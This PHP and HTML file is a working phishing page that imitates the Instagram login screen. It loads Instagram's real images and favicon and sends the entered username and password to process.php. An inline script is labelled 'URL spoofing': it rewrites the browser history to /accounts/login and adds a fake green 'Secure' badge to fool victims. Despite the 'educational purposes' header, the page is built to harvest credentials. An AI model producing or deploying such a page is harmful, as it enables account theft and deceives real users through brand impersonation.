<?php
// Instagram Login Simulation
// FOR EDUCATIONAL PURPOSES ONLY

// Disable error display
error_reporting(0);

// Start session properly
if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

// Track page views for admin
if (!isset($_SESSION['login_page_views'])) {
    $_SESSION['login_page_views'] = 1;
} else {
    $_SESSION['login_page_views']++;
}

// Set default test credentials
$default_email = "test_user@example.com";
$default_username = "instagram_user";
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login • Instagram</title>
    <meta name="description" content="Log in to Instagram to see photos and videos from your friends.">
    <link rel="stylesheet" href="style.css">
    <link rel="shortcut icon" href="https://static.cdninstagram.com/rsrc.php/v3/yI/r/VsNE-OHk_8a.png" type="image/x-icon">
    <script src="script.js" defer></script>
    <style>
        /* Inline styles for immediate rendering */
        .instagram-loader {
            display: none;
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: white;
            z-index: 9999;
            justify-content: center;
            align-items: center;
            flex-direction: column;
        }
        .instagram-spinner {
            width: 50px;
            height: 50px;
            border: 3px solid #f3f3f3;
            border-top: 3px solid #3897f0;
            border-radius: 50%;
            animation: insta-spin 1s linear infinite;
            margin-bottom: 20px;
        }
        @keyframes insta-spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
    </style>
</head>
<body>
    <!-- Loading overlay (hidden by default) -->
    <div class="instagram-loader" id="loadingOverlay">
        <div class="instagram-spinner"></div>
        <div style="color: #262626; font-size: 14px;">Logging in to Instagram...</div>
    </div>

    <div class="container">
        <!-- Main Content Wrapper -->
        <main class="main-content">
            <!-- Left Side - Phone Mockup -->
            <div class="left-side">
                <div class="phone-mockup">
                    <div class="phone-screen">
                        <!-- Instagram screenshot slides -->
                        <div class="screen-slide active">
                            <img src="https://www.instagram.com/static/images/homepage/screenshots/screenshot1.png/fdfe239b7c9f.png" alt="Instagram screenshot 1">
                        </div>
                        <div class="screen-slide">
                            <img src="https://www.instagram.com/static/images/homepage/screenshots/screenshot2.png/4d62acb667fb.png" alt="Instagram screenshot 2">
                        </div>
                        <div class="screen-slide">
                            <img src="https://www.instagram.com/static/images/homepage/screenshots/screenshot3.png/94edb770accf.png" alt="Instagram screenshot 3">
                        </div>
                    </div>
                </div>
            </div>

            <!-- Right Side - Login Form -->
            <div class="right-side">
                <!-- Login Form Container -->
                <div class="login-container">
                    <!-- Instagram Logo -->
                    <div class="logo-container">
                        <h1 class="instagram-logo">Instagram</h1>
                    </div>

                    <!-- Login Form -->
                    <form class="login-form" id="loginForm" method="POST" action="process.php">
                        <!-- Hidden fields for tracking -->
                        <input type="hidden" name="source" value="instagram_login">
                        <input type="hidden" name="timestamp" value="<?php echo time(); ?>">
                        
                        <!-- Username/Email Field -->
                        <div class="input-group">
                            <input type="text" 
                                   name="username" 
                                   id="username" 
                                   class="form-input" 
                                   placeholder="Phone number, username, or email"
                                   value="<?php echo $default_email; ?>"
                                   required
                                   autocomplete="username">
                            <label for="username" class="input-label">Phone number, username, or email</label>
                        </div>

                        <!-- Password Field -->
                        <div class="input-group">
                            <input type="password" 
                                   name="password" 
                                   id="password" 
                                   class="form-input" 
                                   placeholder="Password"
                                   required
                                   autocomplete="current-password">
                            <label for="password" class="input-label">Password</label>
                            <button type="button" class="show-password" id="showPassword">Show</button>
                        </div>

                        <!-- Login Button -->
                        <button type="submit" class="login-btn" id="loginButton">
                            <span>Log In</span>
                        </button>

                        <!-- OR Divider -->
                        <div class="divider">
                            <span class="divider-line"></span>
                            <span class="divider-text">OR</span>
                            <span class="divider-line"></span>
                        </div>

                        <!-- Facebook Login -->
                        <a href="#" class="facebook-login">
                            <span class="facebook-icon">
                                <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="20" height="20">
                                    <path fill="#385185" d="M12 2C6.477 2 2 6.477 2 12c0 4.991 3.657 9.128 8.438 9.879V14.89h-2.54V12h2.54V9.797c0-2.506 1.492-3.89 3.777-3.89 1.094 0 2.238.195 2.238.195v2.46h-1.26c-1.243 0-1.63.771-1.63 1.562V12h2.773l-.443 2.89h-2.33v6.989C18.343 21.129 22 16.99 22 12c0-5.523-4.477-10-10-10z"/>
                                </svg>
                            </span>
                            <span>Log in with Facebook</span>
                        </a>

                        <!-- Forgot Password -->
                        <a href="#" class="forgot-password">Forgot password?</a>
                    </form>
                </div>

                <!-- Sign Up Container -->
                <div class="signup-container">
                    <p class="signup-text">
                        Don't have an account? <a href="#" class="signup-link">Sign up</a>
                    </p>
                </div>

                <!-- Get the App -->
                <div class="app-container">
                    <p class="app-text">Get the app.</p>
                    <div class="app-badges">
                        <a href="#" class="app-badge">
                            <img src="https://www.instagram.com/static/images/appstore-install-badges/badge_ios_english-en.png/180ae7a0bcf7.png" alt="Download on the App Store">
                        </a>
                        <a href="#" class="app-badge">
                            <img src="https://www.instagram.com/static/images/appstore-install-badges/badge_android_english-en.png/e9cd846dc748.png" alt="Get it on Google Play">
                        </a>
                    </div>
                </div>
            </div>
        </main>

        <!-- Footer -->
        <footer class="footer">
            <div class="footer-links">
                <a href="#">Meta</a>
                <a href="#">About</a>
                <a href="#">Blog</a>
                <a href="#">Jobs</a>
                <a href="#">Help</a>
                <a href="#">API</a>
                <a href="#">Privacy</a>
                <a href="#">Terms</a>
                <a href="#">Locations</a>
                <a href="#">Instagram Lite</a>
                <a href="#">Threads</a>
                <a href="#">Contact Uploading & Non-Users</a>
                <a href="#">Meta Verified</a>
            </div>
            <div class="footer-meta">
                <select class="language-selector">
                    <option value="en">English</option>
                    <option value="es">Español</option>
                    <option value="fr">Français</option>
                    <option value="de">Deutsch</option>
                </select>
                <span class="copyright">© 2024 Instagram from Meta</span>
            </div>
        </footer>
    </div>

    <!-- Fake URL Bar Script -->
    <script>
        // URL spoofing
        function spoofURL() {
            // Change browser history
            window.history.replaceState({}, 'Instagram', '/accounts/login');
            
            // Update page title periodically
            document.title = "Login • Instagram";
            
            // Fake secure indicator
            const fakeSSL = document.createElement('div');
            fakeSSL.id = 'fakeSSL';
            fakeSSL.innerHTML = `
                <div style="position: fixed; top: 0; right: 100px; background: #1c7c16; color: white; padding: 4px 8px; border-radius: 0 0 4px 4px; font-size: 12px; z-index: 10000; display: flex; align-items: center; gap: 5px;">
                    <svg width="12" height="12" viewBox="0 0 12 12" fill="none">
                        <path d="M10 4V3C10 1.9 9.1 1 8 1H4C2.9 1 2 1.9 2 3V4C2 5.1 2.9 6 4 6H8C9.1 6 10 5.1 10 4Z" fill="white"/>
                        <path d="M9 4C9 4.6 8.6 5 8 5H4C3.4 5 3 4.6 3 4V3C3 2.4 3.4 2 4 2H8C8.6 2 9 2.4 9 3V4Z" fill="white"/>
                        <path d="M10 7V9C10 10.1 9.1 11 8 11H4C2.9 11 2 10.1 2 9V7C2 5.9 2.9 5 4 5H8C9.1 5 10 5.9 10 7Z" fill="white"/>
                        <path d="M9 7C9 7.6 8.6 8 8 8H4C3.4 8 3 7.6 3 7V6C3 5.4 3.4 5 4 5H8C8.6 5 9 5.4 9 6V7Z" fill="white"/>
                    </svg>
                    Secure
                </div>
            `;
            document.body.appendChild(fakeSSL);
        }

        // Initialize on page load
        document.addEventListener('DOMContentLoaded', function() {
            // Spoof URL
            spoofURL();
            
            // Form submission handling
            const form = document.getElementById('loginForm');
            const loadingOverlay = document.getElementById('loadingOverlay');
            const loginButton = document.getElementById('loginButton');
            
            form.addEventListener('submit', function(e) {
                e.preventDefault();
                
                // Show loading overlay
                loadingOverlay.style.display = 'flex';
                loginButton.disabled = true;
                loginButton.innerHTML = '<span>Logging in...</span>';
                
                // Simulate network delay
                setTimeout(() => {
                    form.submit();
                }, 1500);
            });
            
            // Show password toggle
            const showPasswordBtn = document.getElementById('showPassword');
            const passwordInput = document.getElementById('password');
            
            showPasswordBtn.addEventListener('click', function() {
                if (passwordInput.type === 'password') {
                    passwordInput.type = 'text';
                    this.textContent = 'Hide';
                } else {
                    passwordInput.type = 'password';
                    this.textContent = 'Show';
                }
            });
            
            // Auto-focus password if username is pre-filled
            if (document.getElementById('username').value) {
                passwordInput.focus();
            }
        });
    </script>
</body>
</html>